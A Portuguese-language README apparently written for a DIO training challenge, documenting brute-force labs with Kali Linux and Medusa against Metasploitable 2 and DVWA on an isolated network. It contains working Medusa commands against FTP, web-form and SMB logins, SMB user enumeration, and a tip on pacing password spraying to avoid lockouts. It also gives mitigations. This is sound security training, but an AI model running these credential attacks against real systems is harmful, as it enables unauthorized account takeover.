# Ataques de Força Bruta com Kali Linux e Medusa — Laboratório Controlado

Projeto prático desenvolvido para o desafio da **DIO** sobre simulação de ataques de força bruta e medidas de prevenção, utilizando **Kali Linux** e a ferramenta **Medusa** contra ambientes propositalmente vulneráveis (**Metasploitable 2** e **DVWA**), em rede isolada.

> ⚠️ **Aviso ético e legal:** todos os testes descritos neste repositório foram planejados para um **laboratório controlado e isolado**, com máquinas virtuais próprias e ambientes criados para estudo de segurança (Metasploitable 2 e DVWA). Ataques de força bruta contra sistemas de terceiros, sem autorização expressa, são ilegais. O objetivo deste projeto é **defensivo**: compreender a técnica para saber preveni-la.

---

## 📌 Objetivo

Demonstrar, de forma prática e documentada, como ataques de força bruta funcionam em diferentes serviços — **FTP**, **formulário web (DVWA)** e **SMB** — e quais medidas de mitigação reduzem esse risco em ambientes reais.

## 🎯 Objetivos de aprendizagem

- Compreender ataques de força bruta em diferentes serviços (FTP, Web e SMB);
- Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado;
- Documentar processos técnicos de forma clara e estruturada;
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação;
- Utilizar o GitHub como portfólio técnico.

---

## 🧪 Ambiente de laboratório

| Componente | Descrição |
|---|---|
| Hipervisor | VirtualBox |
| VM atacante | Kali Linux |
| VM alvo | Metasploitable 2 (serviços FTP e SMB vulneráveis) |
| Aplicação web vulnerável | DVWA (Damn Vulnerable Web Application) |
| Rede | Host-only (rede interna isolada, sem acesso à internet) |

### Topologia

```text
┌─────────────────────┐        rede host-only        ┌──────────────────────┐
│     Kali Linux      │  ─────────────────────────►  │   Metasploitable 2   │
│  (máquina atacante) │     192.168.56.0/24          │     (máquina alvo)   │
│     Medusa + Nmap   │                              │   FTP · SMB · DVWA   │
└─────────────────────┘                              └──────────────────────┘
```

### Configuração das VMs

1. Instalar o **VirtualBox** e importar as imagens do **Kali Linux** e do **Metasploitable 2**.
2. Em cada VM, configurar o adaptador de rede como **Host-Only Adapter**, garantindo que as máquinas se enxerguem entre si, mas **não** tenham acesso à rede externa.
3. Iniciar as duas VMs e anotar os IPs atribuídos (`ip a` no Kali; `ifconfig` no Metasploitable).
4. No Kali, validar a conectividade com o alvo:

```bash
ping -c 4 <IP_DO_ALVO>
```

5. Fazer o reconhecimento inicial dos serviços expostos com o **Nmap**:

```bash
nmap -sV <IP_DO_ALVO>
```

Serviços de interesse neste laboratório: **FTP (21)**, **HTTP (80)** — onde roda o DVWA — e **SMB (445/139)**.

---

## 🔐 Conceitos fundamentais

### O que é um ataque de força bruta?

É a tentativa automatizada de adivinhar credenciais testando combinações de usuário e senha até encontrar uma válida. A eficácia depende de três fatores: **qualidade da wordlist**, **velocidade das tentativas** e **ausência de controles** (como bloqueio de conta ou rate limiting) no serviço alvo.

### Variações abordadas neste projeto

| Técnica | Descrição |
|---|---|
| **Força bruta clássica** | Testar muitas senhas para um usuário conhecido |
| **Password spraying** | Testar poucas senhas comuns contra muitos usuários, reduzindo bloqueios |
| **Enumeração de usuários** | Descobrir quais usuários existem antes de atacar as senhas |

### A ferramenta Medusa

O **Medusa** é um brute-forcer modular, rápido e paralelo, presente no Kali Linux. Ele suporta diversos protocolos (FTP, HTTP, SMB, SSH, Telnet etc.) por meio de módulos.

Sintaxe básica:

```bash
medusa -h <host> -u <usuário> -P <wordlist_de_senhas> -M <módulo>
```

| Parâmetro | Significado |
|---|---|
| `-h` | Host alvo |
| `-u` / `-U` | Usuário único / arquivo com lista de usuários |
| `-p` / `-P` | Senha única / arquivo com lista de senhas (wordlist) |
| `-M` | Módulo do protocolo (ftp, http, smbnt etc.) |
| `-t` | Número de threads paralelas |
| `-f` | Parar ao encontrar a primeira credencial válida |

---

## 📂 Wordlists utilizadas

As wordlists deste projeto ficam na pasta [`wordlists/`](wordlists/) e são **simples e didáticas**, criadas para o laboratório:

- [`wordlists/usuarios.txt`](wordlists/usuarios.txt) — usuários comuns em ambientes de teste;
- [`wordlists/senhas.txt`](wordlists/senhas.txt) — senhas fracas e previsíveis, típicas de ambientes mal configurados.

Em cenários reais de auditoria, wordlists maiores (como a `rockyou.txt`, já presente no Kali em `/usr/share/wordlists/`) são utilizadas — sempre com autorização.

---

## 🛠️ Cenários executados

### Cenário 1 — Força bruta em FTP (Metasploitable 2)

O serviço FTP do Metasploitable 2 aceita autenticação com credenciais fracas/padrão, cenário clássico de má configuração.

```bash
medusa -h <IP_DO_ALVO> -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4 -f
```

**Validação do acesso:** com a credencial encontrada, conectar via cliente FTP e listar os arquivos do servidor:

```bash
ftp <IP_DO_ALVO>
# informar usuário e senha encontrados
ls
```

**Lição aprendida:** serviços legados com credenciais padrão ou senhas fracas são portas de entrada triviais. FTP, além disso, transmite credenciais **sem criptografia** — em produção, deve ser substituído por SFTP/FTPS.

---

### Cenário 2 — Automação de tentativas em formulário web (DVWA)

O DVWA possui um módulo de *Brute Force* que simula uma tela de login vulnerável, sem bloqueio de tentativas nem CAPTCHA nos níveis mais baixos de segurança.

O Medusa pode automatizar as tentativas contra o formulário usando o módulo `http`, informando o caminho da página, os parâmetros do formulário e a mensagem de erro que indica falha de login:

```bash
medusa -h <IP_DO_ALVO> -u admin -P wordlists/senhas.txt -M http \
  -m DIR:/dvwa/vulnerabilities/brute/ \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m "FAIL=Username and/or password incorrect" \
  -t 4 -f
```

> Observação: o DVWA exige sessão autenticada (cookie `PHPSESSID`) e, nos níveis de segurança mais altos, token anti-CSRF — o que por si só já demonstra como controles simples dificultam a automação do ataque.

**Validação do acesso:** realizar login manual no DVWA com a credencial descoberta e confirmar o acesso à área autenticada.

**Lição aprendida:** formulários de login sem rate limiting, sem bloqueio progressivo e sem MFA permitem automação ilimitada de tentativas.

---

### Cenário 3 — Password spraying em SMB com enumeração de usuários

Antes de atacar senhas, é possível **enumerar usuários** expostos pelo serviço SMB do alvo. Com a lista de usuários em mãos, aplica-se o **password spraying**: poucas senhas comuns testadas contra todos os usuários, técnica que reduz o risco de bloqueio de contas.

Enumeração (exemplo com ferramentas do Kali):

```bash
# Descoberta de compartilhamentos e informações do serviço SMB
smbclient -L //<IP_DO_ALVO> -N
enum4linux -a <IP_DO_ALVO>
```

Spraying com o Medusa (módulo `smbnt`):

```bash
medusa -h <IP_DO_ALVO> -U wordlists/usuarios.txt -p <senha_comum> -M smbnt -t 2
```

Repetir o comando para cada senha comum da lista curta, respeitando intervalos entre as rodadas — em ambientes reais, o spraying é espaçado justamente para não disparar bloqueios.

**Validação do acesso:** com uma credencial válida, listar compartilhamentos autenticado:

```bash
smbclient -L //<IP_DO_ALVO> -U <usuario_encontrado>
```

**Lição aprendida:** mesmo com política de bloqueio de conta, senhas fracas e reutilizadas continuam vulneráveis ao spraying. A defesa eficaz combina senhas fortes, MFA e monitoramento.

---

## 🛡️ Medidas de mitigação

| Medida | Como ajuda |
|---|---|
| **Senhas fortes e únicas** | Aumenta drasticamente o custo do ataque; elimina senhas de wordlists comuns |
| **Autenticação multifator (MFA)** | Mesmo com a senha descoberta, o acesso é barrado |
| **Bloqueio de conta / rate limiting** | Limita tentativas por usuário e por IP |
| **CAPTCHA e desafios progressivos** | Dificultam automação em formulários web |
| **Desativar serviços legados** | FTP e SMBv1, por exemplo, devem ser substituídos/desativados |
| **Credenciais padrão** | Trocar senhas de fábrica de qualquer sistema/serviço |
| **Monitoramento e alertas** | Detectar picos de falhas de login e padrões de spraying |
| **Princípio do menor privilégio** | Limita o impacto caso uma credencial seja comprometida |
| **Atualizações e hardening** | Reduz a superfície de ataque dos serviços expostos |

---

## 📁 Estrutura do repositório

```text
.
├── README.md                  # Documentação principal do projeto
├── wordlists/
│   ├── usuarios.txt           # Lista de usuários para o laboratório
│   └── senhas.txt             # Lista de senhas fracas para o laboratório
├── scripts/
│   ├── 01-reconhecimento.sh   # Reconhecimento com Nmap
│   ├── 02-ftp-bruteforce.sh   # Cenário 1: FTP
│   ├── 03-dvwa-bruteforce.sh  # Cenário 2: formulário web (DVWA)
│   └── 04-smb-spraying.sh     # Cenário 3: SMB + password spraying
├── docs/
│   └── mitigacoes.md          # Detalhamento das medidas de prevenção
└── images/                    # Capturas de tela do laboratório
```

## ▶️ Como reproduzir

1. Monte o laboratório conforme a seção **Ambiente de laboratório** (VirtualBox, rede host-only).
2. Clone este repositório na VM do Kali:

```bash
git clone <URL_DESTE_REPOSITORIO>
cd <PASTA_DO_REPOSITORIO>
```

3. Ajuste o IP do alvo nos scripts (variável `ALVO`) e execute na ordem:

```bash
chmod +x scripts/*.sh
./scripts/01-reconhecimento.sh
./scripts/02-ftp-bruteforce.sh
./scripts/03-dvwa-bruteforce.sh
./scripts/04-smb-spraying.sh
```

---

## 🧠 Reflexões e aprendizados

- A **qualidade da wordlist** importa mais que a velocidade bruta: senhas previsíveis caem em segundos, mesmo com poucos recursos.
- Controles simples — bloqueio de conta, rate limiting, CAPTCHA e MFA — mudam completamente a viabilidade do ataque.
- **Enumeração** é metade do trabalho do atacante: saber quais usuários e serviços existem direciona todo o resto. Reduzir a exposição de informações é defesa.
- Documentar comandos, resultados e validações transforma um teste isolado em **evidência de auditoria** reutilizável.
- Do lado defensivo, o mesmo raciocínio se aplica ao meu trabalho com governança e conscientização: simulações controladas (como campanhas internas de phishing) mostram onde estão os riscos reais antes que um atacante os explore.

## 🔗 Referências

- [Kali Linux — Site oficial](https://www.kali.org/)
- [Medusa — Documentação](https://foofus.net/goons/jmk/medusa/medusa.html)
- [DVWA — Damn Vulnerable Web Application](https://dvwa.co.uk/)
- [Metasploitable 2](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [Nmap — Manual oficial](https://nmap.org/book/man.html)
- [OWASP — Credential Stuffing Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Credential_Stuffing_Prevention_Cheat_Sheet.html)

---

## 👤 Autor

**Thiago Nabiça** — Segurança da Informação | Governança Corporativa

Projeto desenvolvido como parte do desafio prático da DIO sobre Kali Linux e Medusa.
